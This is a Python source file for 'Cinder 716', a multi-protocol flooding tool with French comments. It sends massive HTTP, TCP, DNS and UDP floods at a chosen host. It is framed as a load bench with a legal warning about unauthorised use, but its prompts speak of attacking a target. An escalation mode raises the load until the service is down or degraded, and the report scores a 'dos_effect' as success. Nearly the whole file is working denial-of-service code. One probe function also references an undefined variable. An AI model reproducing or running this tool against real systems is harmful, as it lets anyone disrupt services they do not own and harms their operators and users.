#!/usr/bin/env python3
# language: Python 3, file: Cinder716.py
# Cinder 716 — banc de charge multi-services, mode terminal.
# Cible autorisee uniquement. Reseau prive ou mandat ecrit.

import argparse
import asyncio
import json
import os
import platform
import re
import statistics
import sys
import time
from dataclasses import dataclass, field
from datetime import datetime
from pathlib import Path
from typing import Dict, List, Optional, Tuple

try:
    import aiohttp
    HAS_AIOHTTP = True
except ImportError:
    HAS_AIOHTTP = False


BANNER = r"""
   ______ _           _            ______  _______
  / ____/| (_)___  ___| |__   ___  |__  / / /  _  \
 | /    | | / __|/ _ \ '_ \ / _ \   / / / /| | | |
 | |____| | \__ \  __/ | | |  __/  / /_/ / | |_| |
  \_____|_|_|___/\___|_| |_|\___| /____/_/  |____/
        C I N D E R   7 1 6
"""

WARNING_TEXT = """
Cinder 716 envoie un volume massif de requetes vers une cible.
Utiliser cet outil contre une machine, un reseau ou un service que
tu ne possedes pas, ou pour lequel tu n'as pas de mandat ecrit,
est illegal. En France, l'article 323-1 et suivants du code penal
sanctionnent l'entrave au fonctionnement d'un systeme de traitement
automatise de donnees. Dans la plupart des autres juridictions,
c'est egalement une infraction penale.

Ce script est un banc de charge. Pointe-le sur ta machine, sur ton
reseau local, ou sur une cible autorisee par ecrit.
"""

SERVICES = ("ip", "http", "ssh", "imap", "dns", "tcp", "udp")

DEFAULT_PORTS = {
    "ip": 8000,
    "http": 80,
    "ssh": 22,
    "imap": 143,
    "dns": 53,
    "tcp": 8000,
    "udp": 53,
}

MAX_TOTAL_DEFAULT = 500000
MAX_TOTAL_HARD = 20000000
MAX_ATTEMPTS_HARD = 100
MAX_RPS_HARD = 20000
DEFAULT_WORKERS = 32
DEFAULT_DURATION = 60
DEFAULT_TIMEOUT = 3.0
PROGRESS_INTERVAL = 0.5

HERE = Path(__file__).resolve().parent
HISTORY_FILE = HERE / "cinder716_history.json"
REPORT_FILE = HERE / "cinder716_report.json"
ICON_CANDIDATES = ("cinder.ico", "Cinder.ico", "cinder.png", "Cinder.png",
                   "cinder.svg", "Cinder.svg")

ESCALATION_STEPS = [100, 1000, 50000, 200000, 500000]


# ---------------------------------------------------------------------------
# Historique
# ---------------------------------------------------------------------------

def load_history() -> List[dict]:
    if not HISTORY_FILE.exists():
        return []
    try:
        with open(HISTORY_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        return data if isinstance(data, list) else []
    except Exception:
        return []


def save_history(entries: List[dict]) -> None:
    try:
        with open(HISTORY_FILE, "w", encoding="utf-8") as f:
            json.dump(entries, f, indent=2, ensure_ascii=False)
    except Exception:
        pass


def add_history(event: str, detail: str = "", data: Optional[dict] = None) -> None:
    entries = load_history()
    entries.append({
        "ts": datetime.now().isoformat(timespec="seconds"),
        "event": event,
        "detail": detail,
        "data": data or {},
    })
    save_history(entries)


def render_history(limit: int = 40) -> str:
    entries = load_history()
    if not entries:
        return "  (no history)"
    lines = []
    for e in entries[-limit:]:
        ts = e.get("ts", "?")
        ev = e.get("event", "?")
        de = e.get("detail", "")
        lines.append(f"  [{ts}] {ev}: {de}" if de else f"  [{ts}] {ev}")
    return "\n".join(lines)


# ---------------------------------------------------------------------------
# Affichage
# ---------------------------------------------------------------------------

def draw_banner() -> None:
    print(BANNER)
    print(WARNING_TEXT)


def clear_terminal() -> None:
    os.system("cls" if os.name == "nt" else "clear")


def p(msg: str = "") -> None:
    print(msg)


# ---------------------------------------------------------------------------
# Icone
# ---------------------------------------------------------------------------

def find_icon() -> Optional[Path]:
    for name in ICON_CANDIDATES:
        candidate = HERE / name
        if candidate.exists():
            return candidate
    return None


def icon_status() -> str:
    icon = find_icon()
    if icon is None:
        return f"Failed: no icon found in {HERE} (looked for {', '.join(ICON_CANDIDATES)})"
    return f"Icon found: {icon}"


# ---------------------------------------------------------------------------
# Environnement et permissions
# ---------------------------------------------------------------------------

def check_environment() -> dict:
    info = {
        "python": sys.version.split()[0],
        "platform": platform.platform(),
        "system": platform.system(),
        "release": platform.release(),
        "machine": platform.machine(),
        "executable": sys.executable,
        "in_venv": (hasattr(sys, "real_prefix")
                    or (getattr(sys, "base_prefix", sys.prefix) != sys.prefix)),
        "aiohttp": HAS_AIOHTTP,
        "aiohttp_version": None,
        "cwd": str(Path.cwd()),
        "script_dir": str(HERE),
        "icon": icon_status(),
    }
    if HAS_AIOHTTP:
        try:
            info["aiohttp_version"] = aiohttp.__version__
        except Exception:
            pass
    return info


def check_permissions(script_path: Path) -> Tuple[bool, str]:
    if not script_path.exists():
        return False, "Failed: script introuvable."
    if os.name == "nt":
        return True, "Windows: permissions non requises."
    mode = script_path.stat().st_mode
    if mode & 0o111:
        return True, "Permission d'execution : OK."
    return False, "Failed: I need permission to execute it. Run: chmod +x Cinder716.py"


def print_environment(info: dict) -> None:
    p("")
    p("ENVIRONMENT:")
    p(f"  Python     : {info['python']}")
    p(f"  Platform   : {info['platform']}")
    p(f"  System     : {info['system']} {info['release']} ({info['machine']})")
    p(f"  Executable : {info['executable']}")
    p(f"  In venv    : {info['in_venv']}")
    p(f"  aiohttp    : {info['aiohttp']} ({info['aiohttp_version'] or 'n/a'})")
    p(f"  Script dir : {info['script_dir']}")
    p(f"  Icon       : {info['icon']}")
    p("")


# ---------------------------------------------------------------------------
# Protections
# ---------------------------------------------------------------------------

def validate_target(target: str) -> Tuple[bool, str]:
    if not target or not target.strip():
        return False, "target is empty"
    if len(target) > 253:
        return False, "target too long"
    if target.startswith("-"):
        return False, "target cannot start with '-'"
    if re.match(r"^\d{1,3}(\.\d{1,3}){3}$", target):
        octets = [int(x) for x in target.split(".")]
        if not all(0 <= o <= 255 for o in octets):
            return False, "invalid IPv4 octet"
        return True, "ipv4"
    if re.match(r"^[a-zA-Z0-9]([a-zA-Z0-9\-\.]*[a-zA-Z0-9])?$", target):
        return True, "hostname"
    return False, "invalid target format"


def validate_port(port: int) -> Tuple[bool, str]:
    if not isinstance(port, int):
        return False, "port is not an int"
    if not (1 <= port <= 65535):
        return False, f"port {port} out of range 1-65535"
    return True, "ok"


def validate_load(total: int, attempts: int, workers: int, duration: int,
                  max_rps: int) -> Tuple[bool, str]:
    if total < 1:
        return False, "total must be >= 1"
    if total > MAX_TOTAL_HARD:
        return False, f"total {total} exceeds {MAX_TOTAL_HARD}"
    if attempts < 1:
        return False, "attempts must be >= 1"
    if attempts > MAX_ATTEMPTS_HARD:
        return False, f"attempts {attempts} exceeds {MAX_ATTEMPTS_HARD}"
    if total * attempts > MAX_TOTAL_HARD:
        return False, f"total x attempts ({total * attempts}) exceeds {MAX_TOTAL_HARD}"
    if workers < 1:
        return False, "workers must be >= 1"
    if workers > 512:
        return False, f"workers {workers} exceeds 512"
    if duration < 1:
        return False, "duration must be >= 1"
    if duration > 3600:
        return False, f"duration {duration} exceeds 3600"
    if max_rps < 1:
        return False, "max_rps must be >= 1"
    if max_rps > MAX_RPS_HARD:
        return False, f"max_rps {max_rps} exceeds {MAX_RPS_HARD}"
    return True, "ok"


def confirm_or_abort(auto_yes: bool = False) -> bool:
    if auto_yes:
        return True
    p("Are You sure to launch this attack? (Y/n):")
    while True:
        raw = input("> ").strip().lower()
        if not raw:
            continue
        if raw.startswith("y"):
            return True
        if raw.startswith("n"):
            clear_terminal()
            p("Failed")
            return False
        p("Invalid. y or n.")


# ---------------------------------------------------------------------------
# Questions terminal
# ---------------------------------------------------------------------------

def ask_service() -> str:
    p("Which service are you targeting? (ip, http, ssh, imap, dns, tcp, udp)")
    while True:
        raw = input("> ").strip().lower()
        if raw in SERVICES:
            return raw
        p(f"Invalid. Choose: {', '.join(SERVICES)}")


def ask_target() -> str:
    p("Which Target will you attack? (hostname or IP)")
    while True:
        raw = input("> ").strip()
        ok, _ = validate_target(raw)
        if ok:
            return raw
        p("Invalid. IP or hostname.")


def ask_url() -> str:
    p("Which URL will you attack? (example: http://192.168.1.28:8000/)")
    while True:
        raw = input("> ").strip()
        if not raw:
            p("Empty URL.")
            continue
        m = re.match(r"^(https?)://([^/:]+)(?::(\d+))?(/.*)?$", raw)
        if m:
            return raw
        p("Invalid URL. Must start with http:// or https://")


def ask_port(service: str) -> int:
    default = DEFAULT_PORTS.get(service, 8000)
    p(f"Which port? (default {default} for {service}, Enter to accept)")
    while True:
        raw = input("> ").strip()
        if not raw:
            return default
        if raw.isdigit():
            port = int(raw)
            ok, _ = validate_port(port)
            if ok:
                return port
        p("Invalid port. 1-65535.")


def ask_total() -> int:
    p(f"How many requests/packets? (1-{MAX_TOTAL_HARD}, default {MAX_TOTAL_DEFAULT})")
    while True:
        raw = input("> ").strip()
        if not raw:
            return MAX_TOTAL_DEFAULT
        if raw.isdigit():
            n = int(raw)
            if 1 <= n <= MAX_TOTAL_HARD:
                return n
        p(f"Invalid. 1-{MAX_TOTAL_HARD}.")


def ask_attempts() -> int:
    p(f"How many attempts/passes? (1-{MAX_ATTEMPTS_HARD}, default 1)")
    while True:
        raw = input("> ").strip()
        if not raw:
            return 1
        if raw.isdigit():
            n = int(raw)
            if 1 <= n <= MAX_ATTEMPTS_HARD:
                return n
        p(f"Invalid. 1-{MAX_ATTEMPTS_HARD}.")


def ask_duration() -> int:
    p(f"Maximum duration in seconds? (default {DEFAULT_DURATION})")
    while True:
        raw = input("> ").strip()
        if not raw:
            return DEFAULT_DURATION
        if raw.isdigit():
            n = int(raw)
            if 1 <= n <= 3600:
                return n
        p("Invalid. 1-3600.")


def ask_workers() -> int:
    p(f"How many workers/concurrency? (default {DEFAULT_WORKERS})")
    while True:
        raw = input("> ").strip()
        if not raw:
            return DEFAULT_WORKERS
        if raw.isdigit():
            n = int(raw)
            if 1 <= n <= 512:
                return n
        p("Invalid. 1-512.")


def ask_max_rps() -> int:
    p(f"Maximum requests per second? (default 2000, max {MAX_RPS_HARD})")
    while True:
        raw = input("> ").strip()
        if not raw:
            return 2000
        if raw.isdigit():
            n = int(raw)
            if 1 <= n <= MAX_RPS_HARD:
                return n
        p(f"Invalid. 1-{MAX_RPS_HARD}.")


def ask_mode() -> str:
    p("Installation mode? (automatic / manual)")
    while True:
        raw = input("> ").strip().lower()
        if raw.startswith("a"):
            return "automatic"
        if raw.startswith("m"):
            return "manual"
        p("Invalid. automatic or manual.")


# ---------------------------------------------------------------------------
# Statistiques
# ---------------------------------------------------------------------------

@dataclass
class Stats:
    total: int
    sent: int = 0
    ok: int = 0
    err: int = 0
    lat: List[float] = field(default_factory=list)
    codes: Dict[str, int] = field(default_factory=dict)
    errors: Dict[str, int] = field(default_factory=dict)
    lock: asyncio.Lock = field(default_factory=asyncio.Lock)
    log: List[str] = field(default_factory=list)
    log_limit: int = 5000


def record_error(stats: Stats, name: str) -> None:
    stats.errors[name] = stats.errors.get(name, 0) + 1


def record_code(stats: Stats, code: str) -> None:
    stats.codes[code] = stats.codes.get(code, 0) + 1


def record_log(stats: Stats, line: str) -> None:
    if len(stats.log) < stats.log_limit:
        stats.log.append(line)


async def reserve(stats: Stats, max_rps: int, start: float) -> Optional[bool]:
    async with stats.lock:
        if stats.sent >= stats.total:
            return False
        elapsed = time.monotonic() - start
        if elapsed > 0 and stats.sent >= max_rps * elapsed:
            return None
        stats.sent += 1
        return True


def live_line(stats: Stats, start: float) -> str:
    elapsed = max(time.monotonic() - start, 0.001)
    rps = stats.sent / elapsed
    return (
        f"\rRPS: {rps:8.1f} | sent: {stats.sent:>9} / {stats.total:<9} "
        f"| ok: {stats.ok:>9} | err: {stats.err:>9}"
    )


# ---------------------------------------------------------------------------
# Workers
# ---------------------------------------------------------------------------

async def http_worker(session: aiohttp.ClientSession, url: str, stats: Stats,
                      max_rps: int, start: float, timeout: float) -> None:
    while True:
        granted = await reserve(stats, max_rps, start)
        if granted is False:
            return
        if granted is None:
            await asyncio.sleep(0.002)
            continue
        t0 = time.monotonic()
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=timeout)) as r:
                await r.read()
                code = str(r.status)
            stats.ok += 1
            record_code(stats, code)
            if stats.ok <= 50:
                record_log(stats, f"GET {url} -> {code}")
        except Exception as e:
            name = type(e).__name__
            stats.err += 1
            record_error(stats, name)
            if stats.err <= 50:
                record_log(stats, f"GET {url} -> ERROR {name}")
        stats.lat.append(time.monotonic() - t0)


async def tcp_worker(host: str, port: int, stats: Stats, max_rps: int,
                     start: float, timeout: float, payload: bytes = b"") -> None:
    while True:
        granted = await reserve(stats, max_rps, start)
        if granted is False:
            return
        if granted is None:
            await asyncio.sleep(0.002)
            continue
        t0 = time.monotonic()
        try:
            reader, writer = await asyncio.wait_for(
                asyncio.open_connection(host, port), timeout=timeout
            )
            if payload:
                writer.write(payload)
                await writer.drain()
            writer.close()
            try:
                await writer.wait_closed()
            except Exception:
                pass
            stats.ok += 1
            record_code(stats, "connected")
            if stats.ok <= 50:
                record_log(stats, f"TCP {host}:{port} -> connected")
        except Exception as e:
            name = type(e).__name__
            stats.err += 1
            record_error(stats, name)
            if stats.err <= 50:
                record_log(stats, f"TCP {host}:{port} -> ERROR {name}")
        stats.lat.append(time.monotonic() - t0)


def build_dns_packet(qname: str) -> bytes:
    parts = qname.strip(".").split(".")
    q = b""
    for part in parts:
        b = part.encode("ascii")[:63]
        q += bytes([len(b)]) + b
    q += b"\x00"
    header = b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00"
    question = q + b"\x00\x01\x00\x01"
    return header + question


async def dns_worker(host: str, port: int, stats: Stats, max_rps: int,
                     start: float, timeout: float, qname: str = "example.com") -> None:
    packet = build_dns_packet(qname)
    loop = asyncio.get_running_loop()
    while True:
        granted = await reserve(stats, max_rps, start)
        if granted is False:
            return
        if granted is None:
            await asyncio.sleep(0.002)
            continue
        t0 = time.monotonic()
        try:
            transport, _ = await loop.create_datagram_endpoint(
                asyncio.DatagramProtocol, remote_addr=(host, port)
            )
            transport.sendto(packet)
            transport.close()
            stats.ok += 1
            record_code(stats, "dns_sent")
            if stats.ok <= 50:
                record_log(stats, f"DNS {host}:{port} {qname} -> sent")
        except Exception as e:
            name = type(e).__name__
            stats.err += 1
            record_error(stats, name)
            if stats.err <= 50:
                record_log(stats, f"DNS {host}:{port} -> ERROR {name}")
        stats.lat.append(time.monotonic() - t0)


async def udp_worker(host: str, port: int, stats: Stats, max_rps: int,
                     start: float, timeout: float) -> None:
    payload = b"\x00" * 64
    loop = asyncio.get_running_loop()
    while True:
        granted = await reserve(stats, max_rps, start)
        if granted is False:
            return
        if granted is None:
            await asyncio.sleep(0.002)
            continue
        t0 = time.monotonic()
        try:
            transport, _ = await loop.create_datagram_endpoint(
                asyncio.DatagramProtocol, remote_addr=(host, port)
            )
            transport.sendto(payload)
            transport.close()
            stats.ok += 1
            record_code(stats, "udp_sent")
            if stats.ok <= 50:
                record_log(stats, f"UDP {host}:{port} -> sent")
        except Exception as e:
            name = type(e).__name__
            stats.err += 1
            record_error(stats, name)
            if stats.err <= 50:
                record_log(stats, f"UDP {host}:{port} -> ERROR {name}")
        stats.lat.append(time.monotonic() - t0)


# ---------------------------------------------------------------------------
# Sondes
# ---------------------------------------------------------------------------

async def probe_http(session: aiohttp.ClientSession, url: str, timeout: float) -> dict:
    t0 = time.monotonic()
    try:
        async with session.get(url, timeout=aiohttp.ClientTimeout(total=timeout)) as r:
            await r.read()
            return {"ok": True, "status": r.status,
                    "ms": round((time.monotonic() - t0) * 1000, 1)}
    except Exception as e:
        return {"ok": False, "err": type(e).__name__,
                "ms": round((time.monotonic() - t0) * 1000, 1)}


async def probe_tcp(host: str, port: int, timeout: float) -> dict:
    t0 = time.monotonic()
    try:
        reader, writer = await asyncio.wait_for(
            asyncio.open_connection(host, port), timeout=timeout
        )
        writer.close()
        try:
            await writer.wait_closed()
        except Exception:
            pass
        return {"ok": True, "ms": round((time.monotonic() - t0) * 1000, 1)}
    except Exception as e:
        return {"ok": False, "err": type(e).__name__,
                "ms": round((time.monotonic() - t0) * 1000, 1)}


async def probe_udp(host: str, port: int, timeout: float) -> dict:
    loop = asyncio.get_running_loop()
    fut = loop.create_future()

    class P(asyncio.DatagramProtocol):
        def datagram_received(self, data, addr):
            if not fut.done():
                fut.set_result(True)

        def error_received(self, exc):
            if not fut.done():
                fut.set_exception(exc)

    try:
        transport, _ = await loop.create_datagram_endpoint(P, remote_addr=(host, port))
        transport.sendto(b"\x00")
        try:
            await asyncio.wait_for(fut, timeout=timeout)
            result = {"ok": True}
        except asyncio.TimeoutError:
            result = {"ok": False, "err": "TimeoutError"}
        transport.close()
    except Exception as e:
        result = {"ok": False, "err": type(e).__name__}
    result["ms"] = round((time.monotonic() - t0) * 1000, 1)
    return result


async def run_probe(service: str, host: str, port: int, url: str,
                    timeout: float) -> dict:
    if service in ("ip", "http"):
        async with aiohttp.ClientSession() as s:
            return await probe_http(s, url, timeout)
    if service in ("ssh", "imap", "tcp"):
        return await probe_tcp(host, port, timeout)
    if service in ("dns", "udp"):
        return await probe_udp(host, port, timeout)
    return {"ok": False, "err": "UnknownService"}


# ---------------------------------------------------------------------------
# Diagnostic
# ---------------------------------------------------------------------------

def diagnose(service: str, host: str, port: int, before: dict, after: dict,
             stats: Stats) -> dict:
    d = {"service": service, "host": host, "port": port}
    if not before.get("ok"):
        d["cause"] = "target_unreachable_before"
        d["explain"] = (
            f"Target {host}:{port} did not answer before the load "
            f"({before.get('err', 'unknown')}). Check host, port, firewall, "
            f"or whether the service is running."
        )
        return d
    if stats.sent == 0:
        d["cause"] = "nothing_sent"
        d["explain"] = "No request was sent. Check workers and RPS ceiling."
        return d
    if stats.ok == 0:
        d["cause"] = "all_failed"
        top = sorted(stats.errors.items(), key=lambda x: -x[1])[:3]
        d["explain"] = (
            "Every request failed. Most frequent errors: "
            + ", ".join(f"{k}={v}" for k, v in top)
            + ". Target probably refuses connections or drops them."
        )
        return d
    if not after.get("ok"):
        d["cause"] = "target_down_after"
        d["explain"] = (
            f"Target answered before the load but not after "
            f"({after.get('err', 'unknown')}). The load took it down."
        )
        return d
    if after.get("ms", 0) > before.get("ms", 0) * 3:
        d["cause"] = "target_degraded"
        d["explain"] = (
            f"Target is still up but slower: {before.get('ms')} ms -> "
            f"{after.get('ms')} ms. Load degraded it."
        )
        return d
    d["cause"] = "target_held"
    d["explain"] = (
        f"Target held the load. before={before.get('ms')} ms, "
        f"after={after.get('ms')} ms."
    )
    return d


# ---------------------------------------------------------------------------
# Orchestration
# ---------------------------------------------------------------------------

async def run_attack(service: str, host: str, port: int, url: str,
                     total: int, duration: int, workers: int, max_rps: int,
                     timeout: float) -> Tuple[Stats, dict, dict, float]:
    stats = Stats(total=total)
    start = time.monotonic()

    before = await run_probe(service, host, port, url, timeout)

    tasks: List[asyncio.Task] = []

    if service in ("ip", "http"):
        connector = aiohttp.TCPConnector(limit=workers * 4)
        async with aiohttp.ClientSession(connector=connector) as session:
            for _ in range(workers):
                tasks.append(asyncio.create_task(
                    http_worker(session, url, stats, max_rps, start, timeout)
                ))
            await _watch(tasks, stats, start, duration)
            await asyncio.gather(*tasks, return_exceptions=True)
    elif service in ("ssh", "imap", "tcp"):
        for _ in range(workers):
            tasks.append(asyncio.create_task(
                tcp_worker(host, port, stats, max_rps, start, timeout)
            ))
        await _watch(tasks, stats, start, duration)
        await asyncio.gather(*tasks, return_exceptions=True)
    elif service == "dns":
        for _ in range(workers):
            tasks.append(asyncio.create_task(
                dns_worker(host, port, stats, max_rps, start, timeout)
            ))
        await _watch(tasks, stats, start, duration)
        await asyncio.gather(*tasks, return_exceptions=True)
    elif service == "udp":
        for _ in range(workers):
            tasks.append(asyncio.create_task(
                udp_worker(host, port, stats, max_rps, start, timeout)
            ))
        await _watch(tasks, stats, start, duration)
        await asyncio.gather(*tasks, return_exceptions=True)

    after = await run_probe(service, host, port, url, timeout)
    dur = max(time.monotonic() - start, 0.001)
    return stats, before, after, dur


async def _watch(tasks: List[asyncio.Task], stats: Stats, start: float,
                 duration: int) -> None:
    deadline = start + duration
    last_draw = 0.0
    while any(not t.done() for t in tasks):
        now = time.monotonic()
        if now > deadline:
            for t in tasks:
                t.cancel()
            break
        if now - last_draw >= PROGRESS_INTERVAL:
            sys.stdout.write(live_line(stats, start))
            sys.stdout.flush()
            last_draw = now
        await asyncio.sleep(0.05)


def build_report(service: str, host: str, port: int, url: str, total: int,
                 stats: Stats, before: dict, after: dict, dur: float,
                 diag: dict) -> dict:
    lat = sorted(stats.lat) or [0.0]
    return {
        "service": service,
        "host": host,
        "port": port,
        "url": url,
        "total_requested": total,
        "total_sent": stats.sent,
        "ok": stats.ok,
        "err": stats.err,
        "seconds": round(dur, 2),
        "rps_actual": round(stats.sent / dur, 1),
        "p50_ms": round(statistics.median(lat) * 1000, 1),
        "p95_ms": round(lat[int(len(lat) * 0.95)] * 1000, 1),
        "p99_ms": round(lat[int(len(lat) * 0.99)] * 1000, 1),
        "codes": stats.codes,
        "errors": stats.errors,
        "probe_before": before,
        "probe_after": after,
        "diagnostic": diag,
        "dos_effect": diag.get("cause") in ("target_down_after", "target_degraded"),
    }


def print_errors(stats: Stats) -> None:
    if not stats.errors:
        return
    p("")
    p("ERRORS:")
    for name, count in sorted(stats.errors.items(), key=lambda x: -x[1]):
        p(f"  {name}: {count}")


# ---------------------------------------------------------------------------
# Escalade
# ---------------------------------------------------------------------------

def run_escalation(service: str, host: str, port: int, url: str,
                   duration: int, workers: int, max_rps: int,
                   timeout: float) -> Tuple[bool, List[dict]]:
    results = []
    for step in ESCALATION_STEPS:
        p("")
        p(f"[escalate] step={step} requests")
        stats, before, after, dur = asyncio.run(
            run_attack(service, host, port, url, step, duration, workers,
                       max_rps, timeout)
        )
        diag = diagnose(service, host, port, before, after, stats)
        report = build_report(service, host, port, url, step, stats, before,
                              after, dur, diag)
        results.append(report)
        p(json.dumps(report, indent=2))
        if report["dos_effect"]:
            p("")
            p("Finished")
            p(f"Target down or degraded at step={step}.")
            return True, results
    p("")
    p("Failed")
    p("Target held every escalation step up to the cap.")
    return False, results


# ---------------------------------------------------------------------------
# Resolution des flags
# ---------------------------------------------------------------------------

def resolve_target_from_flags(a) -> Tuple[Optional[str], Optional[str],
                                          Optional[int], Optional[str]]:
    service = a.service
    target = a.target
    port: Optional[int] = a.port
    url: Optional[str] = None

    if a.ip:
        target = a.ip
        service = service or "ip"
    if a.dns:
        target = a.dns
        service = service or "dns"
    if a.url:
        url = a.url
        m = re.match(r"^https?://([^/:]+)(?::(\d+))?", a.url)
        if m:
            target = m.group(1)
            if m.group(2) and not port:
                port = int(m.group(2))
            service = service or "http"

    if isinstance(a.port_short, str) and a.port_short.lower() == "url":
        url = ask_url()
        m = re.match(r"^https?://([^/:]+)(?::(\d+))?", url)
        if m:
            target = m.group(1)
            if m.group(2) and not port:
                port = int(m.group(2))
            service = service or "http"
    elif isinstance(a.port_short, str) and a.port_short.isdigit():
        port = int(a.port_short)

    if service is None and target is not None:
        service = "ip"

    return service, target, port, url


# ---------------------------------------------------------------------------
# Mode terminal
# ---------------------------------------------------------------------------

def interactive_setup() -> Tuple[str, str, int, int, int, int, int, int]:
    p("")
    p("=== CINDER 716 — INTERACTIVE SETUP ===")
    p("")
    service = ask_service()
    target = ask_target()
    port = ask_port(service)
    total = ask_total()
    attempts = ask_attempts()
    workers = ask_workers()
    duration = ask_duration()
    max_rps = ask_max_rps()
    return service, target, port, total, attempts, workers, duration, max_rps


def run_cli(argv: List[str]) -> int:
    ap = argparse.ArgumentParser(add_help=True)
    ap.add_argument("--cli", action="store_true", help="mode terminal")
    ap.add_argument("--service", choices=SERVICES)
    ap.add_argument("--target")
    ap.add_argument("--port", type=int)
    ap.add_argument("--total", type=int)
    ap.add_argument("--duration", type=int)
    ap.add_argument("--workers", type=int)
    ap.add_argument("--max-rps", type=int)
    ap.add_argument("--mode", choices=("automatic", "manual"))
    ap.add_argument("--escalate", action="store_true")
    ap.add_argument("--yes", action="store_true")
    ap.add_argument("-i", "--ip")
    ap.add_argument("-d", "--dns")
    ap.add_argument("-u", "--url")
    ap.add_argument("-p", "--port-short", type=str)
    ap.add_argument("-r", "--total-short", type=int)
    ap.add_argument("-t", "--attempts", type=int, default=1)
    a = ap.parse_args(argv)

    clear_terminal()
    draw_banner()

    ok, msg = check_permissions(Path(__file__).resolve())
    p(msg)
    add_history("permission_check", msg)

    if not ok:
        p("")
        p("Failed")
        return 1

    info = check_environment()
    print_environment(info)

    if not info["aiohttp"]:
        p("Failed: aiohttp manquant. pip install -r requirements.txt")
        return 1

    p("HISTORY (before):")
    p(render_history(20))
    p("")

    if a.attempts < 1:
        p("Failed: -t must be >= 1.")
        return 1
    if a.attempts > MAX_ATTEMPTS_HARD:
        p(f"Failed: -t capped at {MAX_ATTEMPTS_HARD}.")
        return 1

    no_flags = not (a.ip or a.dns or a.url or a.target or
                    a.service or a.port or a.port_short or
                    a.total or a.total_short)

    if no_flags and not a.escalate:
        service, target, port, total, attempts, workers, duration, max_rps = interactive_setup()
        a.attempts = attempts
    else:
        service, target, port, url = resolve_target_from_flags(a)

        if port is None and service is not None:
            port = DEFAULT_PORTS.get(service, 8000)

        auto_flags = bool(
            (a.ip or a.dns or a.url or a.port_short)
            and (a.total or a.total_short)
        )

        if a.escalate and service and target:
            url = url or (f"http://{target}:{port}/" if service in ("ip", "http")
                          else f"{service}://{target}:{port}")
            duration = a.duration or DEFAULT_DURATION
            workers = a.workers or DEFAULT_WORKERS
            max_rps = a.max_rps or 2000
            if not confirm_or_abort(a.yes):
                return 1
            success, _ = run_escalation(service, target, port, url, duration,
                                        workers, max_rps, DEFAULT_TIMEOUT)
            return 0 if success else 1

        if auto_flags and a.mode is None:
            mode = "automatic"
        else:
            mode = a.mode or ask_mode()
        add_history("mode_selected", mode)

        if mode == "automatic":
            service = service or "http"
            target = target or "127.0.0.1"
            port = port or DEFAULT_PORTS.get(service, 8000)
            total = a.total or a.total_short or MAX_TOTAL_DEFAULT
            duration = a.duration or DEFAULT_DURATION
            workers = a.workers or DEFAULT_WORKERS
            max_rps = a.max_rps or 2000
            p("Automatic mode: defaults applied.")
        else:
            service = service or ask_service()
            target = target or ask_target()
            port = port or ask_port(service)
            total = a.total or a.total_short or ask_total()
            duration = a.duration or ask_duration()
            workers = a.workers or ask_workers()
            max_rps = a.max_rps or ask_max_rps()

    # Protections finales
    ok, why = validate_target(target)
    if not ok:
        p(f"Failed: {why}")
        return 1
    ok, why = validate_port(port)
    if not ok:
        p(f"Failed: {why}")
        return 1
    ok, why = validate_load(total, a.attempts, workers, duration, max_rps)
    if not ok:
        p(f"Failed: {why}")
        return 1

    if not url:
        if service in ("ip", "http"):
            url = f"http://{target}:{port}/"
        else:
            url = f"{service}://{target}:{port}"

    total_all = total * a.attempts

    p("")
    p(f"Service    : {service}")
    p(f"Target     : {target}")
    p(f"Port       : {port}")
    p(f"URL        : {url}")
    p(f"Requests   : {total} x {a.attempts} attempt(s) = {total_all}")
    p(f"Duration   : {duration}s")
    p(f"Workers    : {workers}")
    p(f"Max RPS    : {max_rps}")
    p("")

    add_history("configured",
                f"{service} {target}:{port} total={total} attempts={a.attempts} "
                f"duration={duration} workers={workers} rps={max_rps}")

    if not (a.yes or confirm_or_abort(a.yes)):
        add_history("cancelled_by_user", "confirmation refused")
        return 1

    p("Launching...")
    successes = 0
    last_report = None
    for attempt in range(1, a.attempts + 1):
        p("")
        p(f"[attempt {attempt}/{a.attempts}] launching {total} requests...")
        try:
            stats, before, after, dur = asyncio.run(
                run_attack(service, target, port, url, total, duration,
                           workers, max_rps, DEFAULT_TIMEOUT)
            )
        except KeyboardInterrupt:
            p("")
            p("Failed")
            p("Interrupted by user.")
            add_history("interrupted", f"attempt {attempt}")
            return 1
        except Exception as e:
            p("")
            p("Failed")
            p(f"Fatal: {type(e).__name__}: {e}")
            add_history("fatal", f"{type(e).__name__}: {e}")
            return 1

        sys.stdout.write("\n")
        sys.stdout.flush()

        diag = diagnose(service, target, port, before, after, stats)
        report = build_report(service, target, port, url, total, stats, before,
                              after, dur, diag)
        report["attempt"] = attempt
        report["attempts_total"] = a.attempts
        last_report = report

        p(json.dumps(report, indent=2))
        print_errors(stats)

        p("")
        p(f"Diagnostic  : {diag['cause']}")
        p(f"Explain     : {diag['explain']}")

        attempt_ok = stats.sent >= total and (stats.ok > 0 or report["dos_effect"])
        if attempt_ok:
            successes += 1

        if report["dos_effect"]:
            p("")
            p(f"dos_effect reached at attempt {attempt}.")
            break

    p("")
    p("HISTORY (after):")
    p(render_history(40))
    p("")

    if last_report is not None:
        try:
            with open(REPORT_FILE, "w", encoding="utf-8") as f:
                json.dump(last_report, f, indent=2)
        except Exception:
            pass

    success = successes > 0 and last_report is not None and (
        last_report["dos_effect"] or successes == a.attempts
    )
    add_history(
        "attack_done",
        f"{service} {target}:{port} attempts={a.attempts} "
        f"successes={successes} success={success}",
        {"diagnostic": last_report["diagnostic"]["cause"] if last_report else None}
    )
    p(f"Attempts: {successes}/{a.attempts} successful")
    p("Finished" if success else "Failed")
    return 0 if success else 1


def main() -> int:
    argv = sys.argv[1:]
    if "--cli" in argv:
        return run_cli(argv)
    return run_cli(argv)


if __name__ == "__main__":
    sys.exit(main())
